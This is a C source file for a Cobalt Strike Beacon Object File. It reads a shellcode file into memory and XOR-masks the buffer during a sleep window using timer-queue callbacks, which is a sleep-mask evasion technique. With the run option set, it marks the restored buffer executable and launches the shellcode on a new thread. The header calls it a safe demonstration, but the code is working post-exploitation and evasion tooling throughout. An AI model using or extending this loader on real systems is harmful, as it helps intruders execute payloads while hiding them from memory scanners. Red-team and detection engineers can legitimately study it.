/*
 * bof-timer-obf <shellcode-file> [seconds] [run]
 *
 * Staged-buffer timer masking primitive.  The payload file is copied into a
 * private heap allocation; a timer-queue callback XOR-masks the whole buffer
 * at the start of the sleep window and a second timer callback restores it
 * at the end.  `seconds` defaults to 5.  With run=1 the restored payload is
 * made RX and started on a new thread after the masking window; with run=0
 * (default) it is left unexecuted and the buffer is freed.
 *
 * IMPORTANT: this does NOT mask arbitrary live Beacon memory.  It masks only
 * the staged payload buffer owned by this BOF, and is a safe staging
 * primitive/demonstration of timer-driven memory obfuscation.  The masking
 * key is ephemeral, never stored in the persisted record, and never printed.
 *
 * A small BOF_TIMER_OBF_RECORD is stored via BeaconAddValue() so
 * bof-sleepmask-check can report the last run and verify timer readiness.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "timerstate.h"

typedef struct _TIMER_OBF_CTX {
    CRITICAL_SECTION lock;
    unsigned char *buf;
    DWORD size;
    ULONGLONG key;
    int state;          /* 0=plain, 1=masked, 2=restored */
    int failed;
    DWORD cycles;
    HANDLE done_event;
} TIMER_OBF_CTX;

static unsigned long long next_rand(unsigned long long *s)
{
    unsigned long long x = *s;
    x ^= x >> 12;
    x ^= x << 25;
    x ^= x >> 27;
    *s = x;
    return x * 0x2545F4914F6CDD1DULL;
}

static void xor_stream(unsigned char *buf, DWORD len, unsigned long long seed)
{
    unsigned long long state = seed ? seed : 1;
    unsigned long long word = 0;
    DWORD i;
    int have = 0;

    for (i = 0; i < len; i++) {
        if (!have) {
            word = next_rand(&state);
            have = 8;
        }
        buf[i] ^= (unsigned char)(word & 0xff);
        word >>= 8;
        have--;
    }
}

static VOID WINAPI timer_mask_cb(PVOID param, BOOLEAN fired)
{
    TIMER_OBF_CTX *c = (TIMER_OBF_CTX *)param;
    (void)fired;
    if (!c) return;

    KERNEL32$EnterCriticalSection(&c->lock);
    if (c->state == 0) {
        xor_stream(c->buf, c->size, c->key);
        c->state = 1;
    }
    KERNEL32$LeaveCriticalSection(&c->lock);
}

static VOID WINAPI timer_unmask_cb(PVOID param, BOOLEAN fired)
{
    TIMER_OBF_CTX *c = (TIMER_OBF_CTX *)param;
    int signal = 0;
    (void)fired;
    if (!c) return;

    KERNEL32$EnterCriticalSection(&c->lock);
    if (c->state == 1) {
        xor_stream(c->buf, c->size, c->key);
        c->state = 2;
        c->cycles = 1;
        signal = 1;
    } else if (c->state == 0) {
        /* Neither timer ordering nor callback delivery worked as expected. */
        c->failed = 1;
        c->state = 2;
        signal = 1;
    } else if (c->state == 2) {
        signal = 1;
    }
    KERNEL32$LeaveCriticalSection(&c->lock);
    if (signal) (void)KERNEL32$SetEvent(c->done_event);
}

static void persist_record(TIMER_OBF_CTX *c, ULONGLONG start, ULONGLONG end,
                           int completed, int executed, int buffer_kept,
                           ULONG_PTR buf_addr)
{
    BOF_TIMER_OBF_RECORD *old;
    BOF_TIMER_OBF_RECORD *rec;

    rec = (BOF_TIMER_OBF_RECORD *)KERNEL32$VirtualAlloc(NULL, sizeof(*rec),
                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!rec) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[!] could not allocate the timer-obf status record\n");
        return;
    }
    bof_memzero(rec, sizeof(*rec));
    rec->magic = BOF_TIMER_OBF_MAGIC;
    rec->version = BOF_TIMER_OBF_VERSION;
    rec->pid = KERNEL32$GetCurrentProcessId();
    rec->completed = (DWORD)completed;
    rec->start_tick = start;
    rec->end_tick = end;
    rec->duration_ms = (DWORD)(end > start ? end - start : 0);
    rec->bytes = c->size;
    rec->cycles = c->cycles;
    rec->executed = (DWORD)executed;
    rec->final_state = (DWORD)c->state;
    rec->buffer = buffer_kept ? buf_addr : 0;

    old = (BOF_TIMER_OBF_RECORD *)BeaconGetValue(BOF_TIMER_OBF_KEY);
    if (old) {
        if (bof_mem_readable(old) && old->magic == BOF_TIMER_OBF_MAGIC) {
            (void)BeaconRemoveValue(BOF_TIMER_OBF_KEY);
            (void)KERNEL32$VirtualFree(old, 0, MEM_RELEASE);
        } else {
            (void)BeaconRemoveValue(BOF_TIMER_OBF_KEY);
        }
    }
    if (!BeaconAddValue(BOF_TIMER_OBF_KEY, rec)) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[!] BeaconAddValue failed; last-run record was not kept\n");
        (void)KERNEL32$VirtualFree(rec, 0, MEM_RELEASE);
    }
}

void go(char *args, int alen)
{
    datap parser;
    char *path;
    int plen = 0, seconds = 5, run = 0;
    unsigned char *data = NULL;
    unsigned int size = 0;
    TIMER_OBF_CTX *ctx = NULL;
    HANDLE q = NULL, tmask = NULL, tunmask = NULL, ev = NULL;
    DWORD duration_ms;
    DWORD wait_rc;
    ULONGLONG start = 0, end = 0;
    int setup_ok = 0, completed = 0, executed = 0, buffer_kept = 0;
    DWORD old = 0, tid = 0;
    HANDLE th = NULL;

    BeaconDataParse(&parser, args, alen);
    path = BeaconDataExtract(&parser, &plen);
    seconds = BeaconDataInt(&parser);
    run = BeaconDataInt(&parser);
    if (!path || !path[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: timer-obf <shellcode-file> [seconds] [run]\n");
        return;
    }
    if (seconds <= 0 || seconds > 3600) seconds = 5;
    if (run < 0 || run > 1) run = 0;

    if (bof_read_file(path, &data, &size) != 0) {
        bof_error_text("shellcode", "cannot read the payload file");
        bof_error_context("path", path);
        return;
    }
    if (size < 16) {
        BeaconPrintf(CALLBACK_ERROR, "payload is too small (%u bytes)\n", size);
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }

    ctx = (TIMER_OBF_CTX *)KERNEL32$VirtualAlloc(NULL, sizeof(*ctx),
                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!ctx) {
        bof_error_win32("VirtualAlloc(timer context)", KERNEL32$GetLastError(),
                        "cannot allocate persistent timer callback context");
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }
    bof_memzero(ctx, sizeof(*ctx));
    ctx->buf = data;
    ctx->size = (DWORD)size;
    ctx->key = (ULONGLONG)KERNEL32$GetTickCount64() ^
               (ULONGLONG)(ULONG_PTR)data ^ 0x9E3779B97F4A7C15ULL;
    if (!ctx->key) ctx->key = 1;
    KERNEL32$InitializeCriticalSection(&ctx->lock);

    ev = KERNEL32$CreateEventA(NULL, TRUE, FALSE, NULL);
    q = KERNEL32$CreateTimerQueue();
    if (!ev || !q) {
        bof_error_win32("timer setup", KERNEL32$GetLastError(),
                        "cannot create event/timer queue");
        goto cleanup;
    }
    ctx->done_event = ev;

    duration_ms = (DWORD)seconds * 1000;
    start = (ULONGLONG)KERNEL32$GetTickCount64();
    if (!KERNEL32$CreateTimerQueueTimer(&tmask, q, timer_mask_cb, ctx,
                                        0, 0, WT_EXECUTEONLYONCE)) {
        bof_error_win32("CreateTimerQueueTimer(mask)",
                        KERNEL32$GetLastError(),
                        "cannot schedule the masking callback");
        goto cleanup;
    }
    if (!KERNEL32$CreateTimerQueueTimer(&tunmask, q, timer_unmask_cb, ctx,
                                        duration_ms, 0, WT_EXECUTEONLYONCE)) {
        bof_error_win32("CreateTimerQueueTimer(unmask)",
                        KERNEL32$GetLastError(),
                        "cannot schedule the restore callback");
        goto cleanup;
    }
    setup_ok = 1;
    wait_rc = KERNEL32$WaitForSingleObject(ev, duration_ms + 10000);
    if (wait_rc != WAIT_OBJECT_0) {
        bof_error_text("WaitForSingleObject(timer)",
                       wait_rc == WAIT_TIMEOUT ? "restore callback timed out"
                                               : "event wait failed");
    }

cleanup:
    if (q) {
        /* Wait for every callback to finish before freeing the context. */
        (void)KERNEL32$DeleteTimerQueueEx(q, INVALID_HANDLE_VALUE);
        q = NULL;
    }
    if (ctx) {
        end = (ULONGLONG)KERNEL32$GetTickCount64();
        if (setup_ok && ctx->state == 2 && !ctx->failed && ctx->cycles == 1)
            completed = 1;
        else if (ctx->state == 1) {
            /* Cancel/cleanup happened mid-window: restore the plaintext. */
            xor_stream(ctx->buf, ctx->size, ctx->key);
            ctx->state = 2;
            ctx->failed = 1;
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ Timer-queue staged buffer masking ================\n");
    if (setup_ok)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] staged %u byte(s) at %p; window %d second(s)\n",
                     size, data, seconds);
    else
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[-] timer masking setup failed for %u byte(s)\n", size);

    if (completed) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] mask callback ran, restore callback ran; %u byte(s) "
                     "restored after %lu ms\n",
                     size, (unsigned long)(end > start ? end - start : 0));
    }

    if (setup_ok && completed && run == 1) {
        if (!KERNEL32$VirtualProtect(data, size, PAGE_EXECUTE_READ, &old)) {
            bof_error_win32("VirtualProtect(payload)", KERNEL32$GetLastError(),
                            "cannot make the restored staged buffer executable");
        } else {
            (void)KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(),
                                                 data, size);
            th = KERNEL32$CreateThread(NULL, 0,
                                       (LPTHREAD_START_ROUTINE)data,
                                       NULL, 0, &tid);
            if (!th) {
                bof_error_win32("CreateThread(payload)", KERNEL32$GetLastError(),
                                "cannot start the restored staged payload");
            } else {
                executed = 1;
                buffer_kept = 1;
                BeaconPrintf(CALLBACK_OUTPUT,
                             "[+] payload thread %lu started from restored buffer\n",
                             (unsigned long)tid);
                KERNEL32$WaitForSingleObject(th, 5000);
                KERNEL32$CloseHandle(th);
            }
        }
    } else if (completed) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] run=0: payload is decrypted but was not executed\n");
    }

    if (ctx) {
        persist_record(ctx, start, end, completed, executed, buffer_kept,
                       (ULONG_PTR)data);
        KERNEL32$DeleteCriticalSection(&ctx->lock);
        KERNEL32$VirtualFree(ctx, 0, MEM_RELEASE);
    }
    if (ev) KERNEL32$CloseHandle(ev);
    if (!buffer_kept && data) KERNEL32$VirtualFree(data, 0, MEM_RELEASE);

    if (completed)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] record stored for bof-sleepmask-check; "
                     "this masks only the staged buffer, not Beacon memory\n");
}
